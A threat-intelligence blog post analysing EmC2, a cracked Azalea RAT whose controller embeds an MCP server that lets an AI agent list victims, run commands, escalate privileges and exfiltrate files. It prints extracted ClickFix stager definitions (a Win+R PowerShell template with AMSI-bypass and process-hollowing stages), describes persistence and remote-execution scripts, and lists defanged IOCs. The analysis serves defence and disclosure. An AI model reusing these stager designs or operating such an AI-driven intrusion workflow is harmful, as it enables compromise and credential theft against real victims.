---
title: "Dead Hand: an AI-operated Azalea RAT, pulled off its own open build server"
pubDatetime: 2026-12-26T00:00:00Z
description: "A static teardown of EmC2, one operator's rebrand of the commercial Azalea RAT / AzaleaControl MaaS, recovered from its own exposed build server. 29 plugins, a built-in ClickFix stager generator, and something I couldn't find in any public Azalea reporting: an embedded MCP server that lets an AI agent operate the RAT. Dead Hand is my label for this activity, not a tracked threat group or an attribution to a known actor."
tags: ["malware-analysis","dotnet","rat","c2","clickfix","mcp","threat-hunting"]
---

## Summary

**The server.** An open directory on `hxxp://91.92.33[.]129:8080/` had the whole build-and-control
environment of a .NET/WPF RAT sitting in the open. The operator calls it EmC2. On the dir: the live
controller, its TLS private key, agent builds, client debug logs, a stealer-dump database, and a
separate workshop of about 460 build-and-test files.

**The malware.** EmC2 is not a new family. It is one operator's rebrand of the commercial Azalea RAT,
the AzaleaControl MaaS, documented by Rubrik Zero Labs, Pointwild and Brinztech and sold at
`azaleacontrol[.]biz`. The rebrand is skin-deep. 153 UTF-16 `Azalea` strings are still in the
assembly, including BAML/XAML pack URIs like `/Azalea.Client;V1.13.3;component/…`, and so are the
vendor's own backend domains: `azaleacontrol[.]biz`, `emc2control[.]biz`, a Tor mirror, and
`2cme.tpyrcorex[.]com`, which is "xerocrypt" spelled backwards. The operator's `patch_plugins.ps1`
even does the renaming by hand, `Core Azalea Agent` to `Core EmC2 Agent`. Defender calls the
controller `Trojan:MSIL/AzaleaRat`.

**The new part.** The controller embeds an MCP (Model Context Protocol) server. I couldn't find it in
any public Azalea write-up, it carries none of the vendor's obfuscation, and it hands 13 agent-control
tools to an external AI agent. That's the thing I hadn't seen before: a deployed commodity RAT wired so
a language model can run the intrusion. Whether a real victim fleet was ever driven this way is a
separate question, and what I recovered doesn't settle it. I'm calling the operation **Dead Hand**,
after the Soviet system built to launch a retaliation with no human hand on the trigger. Same idea
here: a language model on the trigger, not a person at the keyboard. Dead Hand is my label for this
activity, not a tracked threat group or an attribution to a known actor.

**The verdict.** Malicious, no doubt about it. The built-in ClickFix stager generator feeds a live
campaign on throwaway domains against Japanese targets. The stealer database I pulled back looks like
the operator's own self-test rather than a real fleet, so I treat the victim count as unproven and say
so every time it comes up.

## Introduction

I found this host the boring way. A FOFA sweep for exposed C2-style listeners turned up
`91.92.33[.]129` with an open directory on `:8080`, and urlscan showed it still answering with HTTP
200 on 24 December 2026. What made it worth a full teardown wasn't the listing. It was what the
operator had left lying in it: not only payloads, but the controller's own source-built binary, its
TLS private key, and the debug logs from the sessions that drove it.

The server is really two directories doing two jobs. The web root (`/`) is the running C2: the
published `EmC2Client` console, its `emc2-server.pfx` TLS key, `license.lic`, timestamped agent builds,
and rotated `dlg*.txt` debug logs. `/dl/` is a separate workshop, about 460 files of build scripts,
throwaway lab agents, an MCP test harness, SOCKS tunnelers, HVNC probes, and a hand-picked set of
privilege-escalation PoCs. One directory is where the operator runs EmC2. The other is where they build
and rehearse it.

| Path | What it is |
|---|---|
| `/` (web root) | Running C2: `EmC2Client.dll/.exe/.pdb`, `emc2-server.pfx`, `license.lic`, `agent_*.exe` builds, `dlg*.txt` debug logs, `Stealer_Cookies_*.csv` |
| `/plugins/` | 30 encrypted `.bin` modules (29 manifest plugins + `agent.bin` template) + `manifest.json` |
| `/certs/` | `server.pfx` |
| `/dl/` | ~460-file build-and-test workshop: build scripts, lab agents, MCP harness, tunnelers, LPE PoCs, 5× stealer-dump DBs |
| `recv/`, `stealer/`, `win-x64/`, `wwwroot/` | Linked but not enumerated: re-fetching live attacker infra would be active contact |

The rest of this post runs in two arcs. First the controller binary itself: what it is, how it's
built, the MCP plane, the plugins, the ClickFix generator. Then the operator: the workshop, the
infrastructure, and what the artifacts do and don't say about who's behind it.

---

## Contents

**The controller binary**

- [The controller binary: apphost vs managed assembly](#the-controller-binary-apphost-vs-managed-assembly)
- [Entry point and the composition root](#entry-point-and-the-composition-root)
- [The MCP control plane: an AI-operated RAT](#the-mcp-control-plane-an-ai-operated-rat)
- [C2 communications](#c2-communications)
- [Build pipeline, crypter and crypter-as-a-service](#build-pipeline-crypter-and-crypter-as-a-service)
- [Stager generation: ClickFix is a built-in feature](#stager-generation-clickfix-is-a-built-in-feature)
- [The plugin system: 29 capabilities](#the-plugin-system-29-capabilities)
- [Licensing: a commercial product, run cracked](#licensing-a-commercial-product-run-cracked)

**The operator**

- [Operator tradecraft: inside the workshop](#operator-tradecraft-inside-the-workshop)
- [Infrastructure and attribution](#infrastructure-and-attribution)

**Reference**

- [High-level execution flow](#high-level-execution-flow) · [IOCs](#indicators-of-compromise-defanged) · [YARA](#yara-starter)
- [Observations vs. inferences](#observations-vs-inferences) · [Peer cluster](#peer-cluster-not-lineage) · [References](#references)
- [Appendix A: Extracted stager definitions](#appendix-a-extracted-stager-definitions)

> **How I looked at it.** Static first. I recovered the resources, metadata and C# from `EmC2Client.dll`
> with ILSpy (`ilspycmd`) and a small PE/.NET resource extractor. Nothing was executed. I did fetch the
> operator's agent binaries to the analysis host, but Windows Defender quarantined them on write (it flags
> them `Trojan:MSIL/AzaleaRat`), so none ran and I kept none of them. All IOCs are defanged.

---

## The controller binary: apphost vs managed assembly

The open directory shipped the operator's console as a published .NET app. Two files matter:

| File | What it is |
|---|---|
| `EmC2Client.exe` | **Native apphost bootstrapper** (C++ stub). Not the code. |
| `EmC2Client.dll` | The managed assembly. 13 MB, 4,326 types, 25,776 methods. This is the real target. |

![EmC2Client.exe open directory listing](/assets/images/blog3/00-opendir-listing.png)

A common beginner trap: load the `.exe` in dnSpy and you see only native PE sections, no managed tree,
because it's just the loader. Detect It Easy confirms it:

![DIE: EmC2Client.exe is the .NET Core loader (C++ apphost)](/assets/images/blog3/03-die-exe-dotnet-loader.png)

> `Compiler: Microsoft Visual C/C++ … Language: C++ … Library: .NET Core (Loader)`

![dnSpy on the .exe shows only PE sections, no .NET metadata](/assets/images/blog3/01-dnspy-exe-native-apphost.png)

The fix is to load **`EmC2Client.dll`** (with `EmC2Client.pdb` beside it).

- **File:** `EmC2Client.dll`
- **Type:** .NET assembly (PE32+ / x64), WPF (`Wpf.Ui`, `CommunityToolkit.Mvvm`)
- **Size:** 13,089,792 bytes
- **SHA-256:** `76d59d89e7d212b982e9d1a56e3262cfae6055e0b91af25d289856a327945566`
- **MVID:** `a1125387-dd37-45b6-a686-4a4b67249d3a`
- **Branding:** "EmC2" (shield logo)

![EmC2 logo](/assets/images/blog3/02-emc2-logo.png)

> **Note on obfuscation.** Even the client is name-obfuscated (field names such as `contextDecider`,
> `MovePassiveValue` are junk). The `.pdb` resolves metadata tokens but the baked-in names are the
> obfuscated ones, so you will rename as you go.

---

## Entry point and the composition root

Because this is a WPF app, `Main()` is the auto-generated bootstrap and a dead end for logic:

```csharp
// EmC2Client.App.Main()
public static void Main()
{
    App app = new App();
    app.InitializeComponent();   // loads app.xaml
    app.Run();                   // WPF message loop
}
```

![dnSpy: App.Main (WPF bootstrap) and the DI container field](/assets/images/blog3/04-dnspy-app-main.png)

The real starting point is the dependency-injection composition root. The `App` holds a static
`IServiceProvider` (obfuscated to `contextDecider`), and its service registrations are the architecture
map. Resolving the service graph, and cross-checking the client's own startup log `dlg.txt`, gives:

| Namespace | Responsibility |
|---|---|
| `EmC2.Client.Presentation.*` | WPF UI (Views / Controls / ViewModels / Dialogs) |
| `EmC2.Client.Core.Services.Builder(.CryptPool)` | agent **build + crypter** pipeline |
| `EmC2.Server.Core` / `.Data` | **embedded C2 server** |
| `EmC2.Client.Core.Infrastructure.Plugins` | plugin loader |
| `EmC2.Obfuscation(.SelfCheck)` | agent obfuscation + anti-tamper |
| `EmC2.Licensing` | plan/subscription gating |
| `EmC2.Networking` / `EmC2.Comms` | transport |
| **`EmC2.Client.Mcp`** | **AI-agent (MCP) control plane** |

---

## The MCP control plane: an AI-operated RAT

The thing that kept me digging lives in `EmC2.Client.Mcp.McpServerHost`: a hand-rolled JSON-RPC MCP
server. This namespace has no counterpart in any public Azalea write-up. Its code carries none of the
vendor's obfuscation fingerprints (the junk identifiers and hex-XOR constants that fill the
builder/crypter types), and it wires straight to the operator's own autotest sink
(`91.92.33[.]129:9922`, `RunAutoTest*`). So my read is that the MCP plane is this operator's own addition
to the cracked Azalea build, not a vendor feature. Its async methods lay out a standard MCP request loop:

```
AcceptLoop  →  HandleContextAsync  →  ProcessRpcAsync  →  ExecuteToolAsync  →  Tool*  
```

It exposes **13 agent-control tools** to an external LLM:

| MCP tool | Action |
|---|---|
| `ToolListAgents` / `ToolGetAgent` | enumerate / inspect victims |
| `ToolRunCommand` + `AgentShellRunner.RunAsync` / `RawAgentCommandAsync` | execute commands on a victim |
| `ToolRunPrivEsc` | run privilege escalation |
| `ToolUploadFile` / `ToolDownloadFile` | file transfer |
| `ToolListProcesses` / `ToolListDir` | host recon |
| `ToolStartListener` / `ToolStopListener` / `ToolListListeners` | manage C2 listeners |
| `ToolKillAgent`, `ToolBackendInfo` | lifecycle / status |

![Decompiled with ILSpy: McpServerHost.ExecuteToolAsync dispatching the MCP tool calls](/assets/images/blog3/05-mcp-executetool.png)

![Decompiled with ILSpy: ToolRunCommand / RawAgentCommandAsync executing on the selected agent](/assets/images/blog3/06-mcp-toolruncommand.png)

The decompilation confirms the transport is a loopback-only `HttpListener` JSON-RPC endpoint
(`httpListener.Prefixes.Add("http://127.0.0.1:<ephemeral>/")`, route `POST /mcp`, `GET /health`), with no
authentication check in `HandleContextAsync` and no OpenAI or Anthropic SDK embedded. The model runs as a
separate local MCP client on the console box (or over a tunnel) and connects in. It isn't exposed to the
network. In plain terms: the operator points an AI agent at EmC2 and it drives the intrusion on its own,
listing victims, running commands, escalating, exfiltrating.

`BuildTools()` registers the tools with the exact natural-language descriptions and JSON schemas the model
receives, decompiled verbatim:

```csharp
ToolDef("list_agents",  "List C2 agents (implants) known to EMC2. Returns id, hostname, username, os, arch, status, ip, last_seen.", ...);
ToolDef("run_command",  "Run a shell command on an agent and wait for completion. Returns exit_code and combined output.", ...);
ToolDef("upload_file",  "Upload a local file (local_path) or base64 content to the remote agent.", ...);
ToolDef("download_file","Download a file from the remote agent to the C2 machine ...", ...);
ToolDef("run_privesc",  "Run an EmC2 privilege-escalation menu action on an agent ...",
        key: ICMLuaUtil, BadPotato, GetSystemService, GetSystemTaskScheduler,
             CVE202426229, CVE202430088, CVE202435250, GenericPrivEscRedSun,
             CVE202562215, CVE202438193, CVE202640369, CVE202681963);   // more CVEs than the plugin manifest
ToolDef("kill_agent", "Terminate (ExitAgent) an agent; force=true also removes it ...", ...);
ToolDef("start_listener","Start (or add) an EMC2 C2 listener endpoint.", lport required);
// + stop_listener, get_agent, list_processes, list_dir, list_listeners, backend_info
```

One detail worth flagging: `run_privesc` lists privilege-escalation keys that aren't in the plugin manifest,
including recent, actively-exploited LPEs. `CVE-2024-38193` (AFD WinSock) and `CVE-2025-62215` (Windows
Kernel race, on CISA KEV since Nov 2025) are confirmed real. `CVE-2026-40369` and `CVE-2026-81963` are the
identifiers EmC2 uses internally, and I couldn't verify them against a public CVE database.

> This shows up on the host, too. The `dlg*.txt` files are the client's own debug logs (rotated, enabled
> by `debug.flag`), and they happened to capture the operator's AI-driven sessions, alongside hundreds of
> machine-generated `probe_*/lab_*/ui_*/cq_*.ps1` scripts. The base Azalea RAT is well documented, but no
> public Azalea reporting describes an MCP or AI control plane, so this looks like the first case I know of
> where a *deployed* commodity RAT is driven over MCP (earlier public work like `AIMARU-C2` is a
> proof-of-concept). Whether a real victim fleet was run this way is unproven. See *Infrastructure and
> attribution* for the recovered stealer DB and its caveats.

---

## C2 communications

Agents speak MessagePack over TLS, with an extra AES layer and certificate handling:

- `SslStream` / `PeekableSslStream` / `X509Certificate2`: TLS (self-signed cert `CN=WIN-PNVD3SAON7A`)
- `MessagePackSerializer` (`EmC2.AgentDeps.MsgPack.dll`): wire format
- `AesKeyBase64` / `AesIVBase64`: symmetric layer; `RSASignaturePadding` for signing
- Embedded server ports: `8443` (TLS C2), `8080` (HTTP/opendir), `58321` (additional)

The server persists agents to SQLite, recovered from the host's `support.log`:

```sql
CREATE TABLE IF NOT EXISTS Agents (AgentId TEXT PRIMARY KEY, Data BLOB);
INSERT INTO Agents(AgentId, Data) VALUES('-', x'dc001d...');  -- Data = MsgPack beacon blob
```

**Config injection.** The builder bakes the C2 endpoint into each agent via
`IAgentAssemblyPatcher.InjectConfigurationString` / `ReplacePlaceholders` (`serverHost`, `serverPort`,
`agentGuid`, `buildId`, execution `Mutex`). That's how the production C2 `172.93.215[.]222:8443`, seen
in the operator's `!build:172.93.215[.]222:8443` scripts, gets embedded.

**Browser-credential theft beyond the manifest.** `dl/UnwrapAsSystem.cs` (class `EmC2Key`) runs inside a
SYSTEM PowerShell and unwraps Chrome's app-bound encryption key blob (DPAPI machine, then DPAPI user, then
CNG `Google Chromekey1/2`, then XOR, then AES-256-GCM, mirroring `chrome/elevation_service/elevator.cc`).
In other words the stealer is built to beat Chrome v20 app-bound cookie and password protection, which fits
the 275 cookies in the recovered dump. The link between this helper and that dump is inferred, not shown.
`ui_evasion_protectedenv.ps1` UI-automates a "ProtectedEnv" window (`InstallDriverButton`), an evasion or
driver step. The wire trace `msgtap.log` (24,749 frames) is dominated by `cmd 11000`/`11010` (around 20k
frames; these ids show up in the HVNC test's log filter, so medium confidence they're HVNC streams) and
`9000–9004` (command and shell).

**Agent runtime, from the captured sidecars.** The agent builds didn't survive (Defender quarantined them
on write), but their sidecars did. `agent_*.runtimeconfig.json` targets .NET 10
(`Microsoft.NETCore.App 10.0.0`), and `client_config.json` confirms the embedded-server port triad, `8443`
(TLS C2), `8080` (HTTP) and `58321` (non-TLS), and exposes a `cryptoClipperPatterns` field (present,
`null` in the recovered config): the schema for a crypto-clipper that swaps wallet addresses on the
clipboard.

---

## Build pipeline, crypter and crypter-as-a-service

`AgentBuildPipelineService` orchestrates:

```
AgentBuilder / BasicBuilder
  → AgentAssemblyPatcher   (inject C2 config, mutex, GUID)
  → AgentResourceEmbedder  (embed plugins + deps: EmC2.AgentDeps.MsgPack.dll, System.Numerics…)
  → AgentObfuscationService / EmC2Obfuscator   (custom obfuscator: ObfuscatorNetFramework.exe)
  → CrypterService + Loader / NativeLoaderReflectiveDLL   (encrypt payload into a stub)
  → CryptPoolReplenishmentService   (pre-generated crypt pool)
```

![Decompiled with ILSpy, AgentAssemblyPatcher.FindConfigurationType / PatchPropertyGetter: locating and rewriting the agent config property via dnlib](/assets/images/blog3/07-builder-patcher-find.png)

![Decompiled with ILSpy: AgentAssemblyPatcher.InjectConfigurationString baking in the C2 host/port/GUID](/assets/images/blog3/08-builder-assemblypatcher.png)

`EmC2.Obfuscation.SelfCheck` provides *"method survival tests for obfuscated plugins"*, i.e. runtime
anti-tamper. That custom obfuscation is why stock **de4dot** only partially cleans EmC2 agents.

**Crypting is outsourced to a SaaS, not just done locally.** Besides the in-process `CrypterService`, the
build pipeline ships the agent out to external crypter services over HTTPS. `UploadAgentAsync` logs
*"Submitting build to Xerocrypt"* and posts to `hxxps://2cme[.]tpyrcorex[.]com/k5vnuy1crgda/v1/crypt` (UA
`EmC2/1.0`, polls `/result`, returns `cryptedFile`/`buildId`), authenticated with a hard-coded
`Authorization: Bearer` token baked into the DLL (value withheld). The vendor path runs in parallel:
`CryptOnServerAsync(…, authKey, …)` against `azaleacontrol[.]biz/api/crypt/request?authKey=`, then
`/api/crypt/status/`, then `/api/crypt/download/`, plus the
`/api/stubs/{request/bulk,latest-bulk-id,status/bulk,download/public}` set, `/api/auth/account?authKey=`
and an `/api/auth/withdraw?authKey=` (credit/balance) endpoint; licensing posts `{licenseKey, hwid,
version}`. So every "FUD" build leaves a row in a third-party crypter's logs, which is a takedown and
law-enforcement pivot (the embedded token identifies the account). One false positive to flag: the
`AUTHORIZATION_INVALID` string in the DLL is MaxMind GeoIP's error enum, not an auth gate.

*Passive RDAP (2026-12-25):* `tpyrcorex[.]com` was registered 2026-12-21 through NiceNIC (the same
registrar as the `bluedolphin-ip[.]com` lure) behind Cloudflare nameservers, registrant redacted, with no
public site, no contact and no urlscan history, so the crypt service's operator stays unidentified.
"Xerocrypt" is only the label in the malware's log strings (the domain is "xerocrypt" reversed), and it has
nothing to do with the benign 2012 hobby encryption project of the same name. The vendor domain
`azaleacontrol[.]biz` was registered 2025-12-09 via Cloudflare Registrar and, per RDAP, was in its
auto-renew grace period (expiry 2026-12-09).

---

## Stager generation: ClickFix is a built-in feature

EmC2 doesn't just imply ClickFix delivery. It generates it. The embedded `StagerDefinitions`
resources define 8 stager families:

```
winr_powershell · lnk_curl · lnk_fileless · vbs · bat
mshta_direct · mshta_scheduledtask_schtasks · mshta_scheduledtask_cmdlets
```

`winr_powershell` is the literal Win+R, paste-PowerShell ClickFix technique, and the composition YAML
wires in a fake-verification / fake-CAPTCHA decoy:

```yaml
# StagerDefinitions (embedded YAML, abridged)
- id: verificationTokenText
  default: "Verification Token: **************************************"   # decoy pushes real cmd off-screen
stages:
  stage1:  { template: fragments.powershell.stage1.ps1,  obfuscator: powershell-light }
  amsi:    { template: fragments.powershell.amsibypass.ps1, output: amsi,  obfuscator: powershell-full }
  stage2:  { template: fragments.powershell.stage2.ps1,   obfuscator: powershell-full }
  blocks:
    WINDOW_HIDE:       fragments.powershell.window_hide.ps1        # if hideWindow
    TRANSACTED_HOLLOW: fragments.powershell.transactedhollow.ps1   # process hollowing
    WATCHDOG:          fragments.powershell.watchdog.ps1           # if enableProcessMonitoring
    FAKE_VERIFICATION: fragments.powershell.fakeverification.ps1   # ClickFix decoy
urls:
  AMSI:   serverUrl/{amsiBypassGuid}   # split into URL_PART0/1 to evade string detection
  STAGE2: serverUrl/{stage2Guid}
  BINARY: serverUrl/{agentGuid}
```

Supporting UI/code confirms each capability:

- **ClickFix lure:** `FakeVerificationSettings`, `get_FakeVerification`, `VerificationTokenText`, `decoy.ps1`,
  `SkipVerification`, `PasteFromClipboard`.
- **AMSI bypass:** `PatchAmsiScanBuffer`, `GenerateAmsiBypassStage` (in-memory `AmsiScanBuffer` patch; URL
  split to dodge detection).
- **Process injection:** *"Injects into a newly launched svchost process"*, *"Starts cryptocurrency miner
  using transacted hollowing"* → targets `svchost.exe` / `regasm.exe`.
- **Resilience:** *"Process Watchdog keeps the PowerShell stager alive … re-launch it if it crashes."*

### Extracted stager definition (`winr_powershell.yaml`)

I extracted the 8 stager YAMLs directly from the DLL's embedded resources
(`decompiled/stager_fragments/`). The `winr_powershell` definition is unambiguous ClickFix:

```yaml
id: winr_powershell
displayName: Win+R PowerShell
description: PowerShell one-liner for the Windows Run dialog
tags: [powershell, fileless, run-dialog]
parameters:
  - { id: useFakeVerification, type: boolean, default: true,  label: Enable progress indicator }
  - { id: fakeActivityText,    type: string,  default: "Validating Token" }
  - { id: fakeStatusText,      type: string,  default: "Processing" }
  - { id: verificationTokenText, type: string,
      default: "Verification Token: **************************************",
      label: Append after command }        # long decoy pushes the real command off-screen in the Run box
chain: # three-stage
  stage1: irm fetch, serverUrl/{amsiBypassGuid} split head/tail to evade detection
  amsi:   amsibypass.ps1 (+ fake_progress_amsi.ps1 if useFakeVerification), obfuscator: powershell-full
  stage2: fetch serverUrl/{agentGuid} → window_hide + AES-decrypt + transactedhollow + watchdog
output:
  template: 'powershell -c "{stage1}" {verificationTokenText}'   # the exact Run-dialog paste
```

The `powershell-full` obfuscator applies `variableRenaming`, `singleCharVars`,
`stringSplitting (2–3 char chunks)` and `commentNoise`, so every generated lure comes out looking different.

> This moves ClickFix from inference to observed fact: the delivery lures `imnotabotcheck[.]com` and
> `githublabs[.]com` (fake "I am not a bot" pages) are exactly what `winr_powershell + fakeverification`
> produces.

---

## The plugin system: 29 capabilities

Plugins are encrypted `.bin` modules loaded via `EmC2.Client.Core.Infrastructure.Plugins` /
`PluginRepository` against `manifest.json`, which tiers each by **`MinPlan`** (subscription gate).
Recovered without executing anything, from the agent's own manifest: 29 plugins, 53 distinct command
types, each gated by `MinPlan` (Plan 0 core-stager up to Plan 3 top tier). ("29" is the `manifest.json`
figure. The on-disk `/plugins/` directory holds one `.bin` more than that: the 29 manifest modules plus
`agent.bin`, the base agent template the build pipeline stamps into every build (`AgentBuildPipelineService`
loads `plugins/agent.bin`). It is not a capability plugin and is not in the manifest, so the on-disk split
is 29 plugins plus one agent template. The `Stealer.emc2.bin` name is just the operator's rename of the
stock `Stealer.bin` by `patch_plugins.ps1`, not a separate module.)

| Plan | Plugins (command types) |
|---|---|
| 0 | MinimalStager |
| 1 | Agent(core v1.21.15) · SystemInfo(8150) · SystemControl(12003-4) · EventLog(8152-3) · NetworkConnections(8151) · RemoteAudio(11300-2) · WebcamCapture(11200-3) · **HRDP**(19002-8: TermWrap + hidden backdoor admin) |
| 2 | **Stealer**(9800, 20000-20007: browsers/wallets/messengers/VPN/gaming) · **Miner**(4610-1: xmrig/transacted hollow) · **AnyDesk**(19000-1: backdoor acct) |
| 3 | **CredentialDump**(16000/16006: SAM/DPAPI/**DCSync**/fake-login) · **KernelExploits**(9200-2: CVE-2024-26229/30088/35250) · **AntivirusKiller**(9307: Defender off) · **Rootkit**(9308: hides agent proc+binary) · GetSystem(9205) · LocalServiceToSystem(9203: BadPotato) · GenericPrivEsc(9207) · PrivEscFinder(9206) · LateralMovement(9600: SCM) · NetworkScan(18000-5) · InjectShellcode(9801) · RemoteInjector(9802) · LogWipe(14500) · Heatmap(9650) · Loader / NativeLoaderDLL / NativeLoaderReflectiveDLL |

Stealer loot can be pushed to the operator via `PostToDiscordAsync` / `PostToTelegramAsync` (Discord webhook
+ Telegram bot), in addition to the TLS C2.

![Decompiled with ILSpy: StealerIntegrationService / Stealer command dispatch (cmd types 9800, 20000–20007)](/assets/images/blog3/09-stealer-handler.png)

![Decompiled with ILSpy, CredentialDump command handler (cmd types 16000/16006: SAM / DPAPI / DCSync / fake-login)](/assets/images/blog3/10-credentialdump-handler.png)

> Note: these client-side classes issue the commands and parse results. The actual stealer and
> credential-dump *implementation* lives in the encrypted `Stealer.bin` / `CredentialDump.bin` plugins. I
> didn't recover the agent binary or the `.bin` modules here (Defender blocks writing them, and re-fetching
> the opendir would be active contact), so their decompiled code and on-wire MsgPack schema stay a VM-only
> task.

---

## Licensing: a commercial product, run cracked

`EmC2.Licensing` implements online validation: `ValidateLicenseOnlineAsync`, `ActivateLicenseAsync`,
`RefreshLicenseIfNeededAsync`, `GetAllowedPlans`, `PlanSubscriber`. The host's `license.lic`, though,
reads `EmC2-OFFLINE-RELEASE`, and the client was built from a decompiled path
(`...\work\decomp\EmC2.Client...`) with a `BuilderWindowLicensingChecker`. My read: this operator runs a
license-bypassed, cracked copy of a commercial product. They're a user of EmC2, not necessarily its author.

---

## Operator tradecraft: inside the workshop

This section is the workshop, `/dl/`, in detail, because that's where the operator's tradecraft shows
most clearly. Its ~460 files are
agent build scripts (`buildagent.ps1`, `build8/9.ps1`, `do_build.ps1`), a dozen throwaway lab agents
(`labagent*.exe`, `lab6-9.exe`), the MCP test harness (`mcp_test1-8.ps1`, `mcp_persist_*.ps1`), SOCKS
tunnelers (`socks5/6/7.ps1`, `fill_tunnel.ps1`), HVNC probes, and the part I found most telling: a
hand-picked privilege-escalation PoC arsenal dropped in as loose EXEs. `GodPotato-NET4.exe`,
`JuicyPotatoNG.exe`, `PrintSpoofer.exe`, `SweetPotato.exe`, `TrustedHive_PoC.exe`, and `UnwrapAsSystem.cs`
(a Chrome app-bound-encryption / DPAPI-as-SYSTEM unwrap). These are the real tools behind the abstract
`GetSystem`, `LocalServiceToSystem` and `KernelExploits` plugins from *The plugin system*. The operator
builds and tests them here before they turn into `.bin` modules.

- **Delivery:** ClickFix lures `imnotabotcheck[.]com` / `githublabs[.]com` lead to a generated Win+R stager
  (see *Stager generation*) and then the agent. (`boot.ps1`/`boot.cmd` on the dir are the operator's own
  install and autotest harness. They fetch `client.zip` from `91.92.33[.]129:8080` and drive the console via
  `!dialogport`/`!agentsinfo`, not the victim paste.)
- **Persistence:** `installkey.ps1` drops an operator SSH key into `authorized_keys` +
  `administrators_authorized_keys`, enables `sshd`, disables lock screen/sleep; `install_watchdog.ps1`
  creates scheduled task **`emc2agentwatch` (every 1 min)**.
- **Evasion:** `setup.ps1` adds Defender exclusions for `C:\emc2`, `EmC2Client.exe`, `.bin`.
- **Automation:** `dlg*.txt` (client debug logs, enabled by `debug.flag`, that captured the AI sessions) +
  hundreds of `probe_/lab_/ui_/cq_*.ps1` = AI/MCP-driven development and operation. Three concrete mechanisms
  are visible in the captured scripts:
  - **MCP in actual use:** `agentlist.ps1` POSTs `tools/call → list_agents` to `hxxp://127.0.0[.]1:39711/mcp`
    with no auth header and writes the active agents (id | username | computername | status) to
    `mcp_agents_out.txt`. That's direct evidence the MCP plane was exercised, not just present.
  - **File-flag UI harness:** `cmd_push.ps1` fetches `cmd.txt` (e.g. `!refresh`, `!agentsinfo`) from the opendir,
    writes it to `C:\emc2\autotest.flag`, and the client's `RunAutoTest*` code executes it (`!build:…`,
    `!useagent:lab`, `!socks:1089`, `!stream:HVNC`, `!hvncshot:`), returning `autotest-result.txt` to the `:9922` sink.
  - **Remote-exec loop:** `watch.ps1` polls `…:8080/task.txt` every 2 s and `iex`es any change, a
    remote-tasking channel for the AI or operator onto the build box (whether `:9922 /put` is writable by
    third parties, I didn't test).
  A captured stack trace has a build path, `C:\Users\Administrator\Desktop\working\conv-12\work\decomp\…`,
  showing a numbered AI-conversation working directory (`conv-12`) that held the decompiled source the
  operator rebuilt.
- **OPSEC failures left on the dir:** the C2 TLS private key `emc2-server.pfx`, debug symbols
  `EmC2Client.pdb`, the operator SSH key, live stolen cookies `Stealer_Cookies_20261210_081650.csv`, and the
  agent database.

> **What I enumerated, and what I didn't.** I captured directory listings for `/`, `/certs/`, `/dl/` and
> `/plugins/` only. The root also links four directories I did not enumerate: `recv/` (agent inbound drop),
> `stealer/` (loot store), `win-x64/` (build output) and `wwwroot/`, because re-fetching the opendir would
> mean active contact with live attacker infrastructure. So the stolen-data footprint is a floor, not a
> ceiling. The `stealer/` directory's contents are unknown, which is one more reason I treat the
> victim-count figures below as unproven rather than complete.

---

## Infrastructure and attribution

Passive triage of the hosts, plus mining about 15 MB of the client's own debug logs (`dlg*.txt`, enabled by `debug.flag`, which captured the operator's AI-driven sessions), shows the operator segregating infrastructure across four clusters, and it leaks a handful of operator-side artifacts.

**Four segregated roles across three hosters:**

| Role | Host / domain | Hoster · ASN · country |
|---|---|---|
| Build / control console | `91.92.33[.]129` (open-dir :8080) | **DEDIK Services** · AS207043 · DE |
| Operator access + panel | `45.141.235[.]151` (:1337), `93.152.220[.]184` (`main./easy.maxxxxx[.]co`) | **DEDIK Services** · AS207043 · NL |
| Production agent C2 | `172.93.215[.]222:8443` | **DataWagon** · AS27176 · US (*bulletproof*) |
| Delivery / lure | `bluedolphin-ip[.]com` → `185.19.40[.]216` | **1337 Services GmbH** · AS210558 |

The production C2 sits in DataWagon's `172.93.215[.]0/24`, whose sibling `172.93.215[.]118` is an independently confirmed C2/botnet (16 threat-intel sources, last seen 2026-12-21). `.222` itself is still clean in reputation, which fits a fresh, unburned node. (`172.93.215[.]222` never shows up in the logs: it's baked into builds via the client's `!build:172.93.215[.]222:8443` default, not typed by hand.)

None of these hosts share a `/24`. What ties them to one operator is reuse: DEDIK across the DE build box and the NL access/panel, a shared DEDIK RIPE maintainer (`mnt-bg-eurocrypt-1`), and the "MaxMine" persona running through `maxxxxx[.]co` and `maxxminer-*.exe`. That's correlation, not `/24` membership.

**Operator OPSEC leaks (from `dlg*.txt`).** These debug logs show the operator's AI agent ingesting stolen stealer databases and running SQL over them. At least one ingested dump is the operator's own test machine:

- **Persona "MaxMine":** usernames `maxxmine` / `maxxxx`, emails `maxxmine@proton[.]me` and `jokiestpunt@proton[.]me`, a build artifact `maxxminer-20261128-...exe`, and test payloads on `temp[.]sh` (`drop.exe`, `kraken_drop.exe`).
- **Language tell:** the same box carries the username `testuotojas`, Lithuanian for "tester", which points to a Lithuanian-speaking operator.
- **Operator origin:** the console repeatedly connects from `45.141.235[.]151` (Amsterdam, NL), a VPN or jump host.

> **Victim-count caveat.** The recovered stealer DB (`clean_agents5.db`) holds 119 stealer dumps across 21
> agent GUIDs over a 7-day window (2026-12-09 to 12-16). But every machine-identity field (`SystemInfo`,
> `StoredComputerName`, `StoredUsername`) is blank, and the only non-empty credentials are for
> `signup.live.com` and `account.proton.me`, i.e. operator test accounts. The `Agents` table itself is
> empty. That's consistent with the operator's own serial self-test builds, not a confirmed victim fleet, so
> I treat the real-world victim count and provenance as unproven.

> Treat attribution as a hypothesis at medium confidence. It rests on an apparent operator self-infection, not a confirmed identity.

**A live campaign, aimed at Japan.** The delivery host `bluedolphin-ip[.]com` was registered 2026-11-29 (NiceNIC, Cloudflare-fronted) and is a lookalike of the unrelated, legitimate `bluedolphin.io`. It served one thing, a weaponized ZIP named *広告運用シミュレーションテンプレート_2026.zip* ("Ad-Operation Simulation Template"), padded to 40 MB to get past sandbox upload limits (SHA-256 `4eb69546…cfb18`), from origin `185.19.40[.]216` (1337 Services). Its TLS cert was minted in the same hour as the registration. So the built-in ClickFix generator (see *Stager generation*) isn't theoretical. It's running in a live campaign on throwaway domains against Japanese organizations.

> **Attribution caveat.** The DEDIK RIPE objects list an admin, *"HRAMCOVS EDUARDS"* (a Baltic name), but that's the provider or registrant contact and may be DEDIK-side rather than the operator. Put together with the `testuotojas` (Lithuanian) username it points at a Baltic-region operator at medium confidence. It is not an identification.

---

## High-level execution flow

```mermaid
flowchart TD
  L["ClickFix fake-verification lure<br/>imnotabotcheck[.]com / githublabs[.]com"] --> P["victim pastes PowerShell (Win+R)"]
  P --> S1["stage1 → AMSI patch → stage2"]
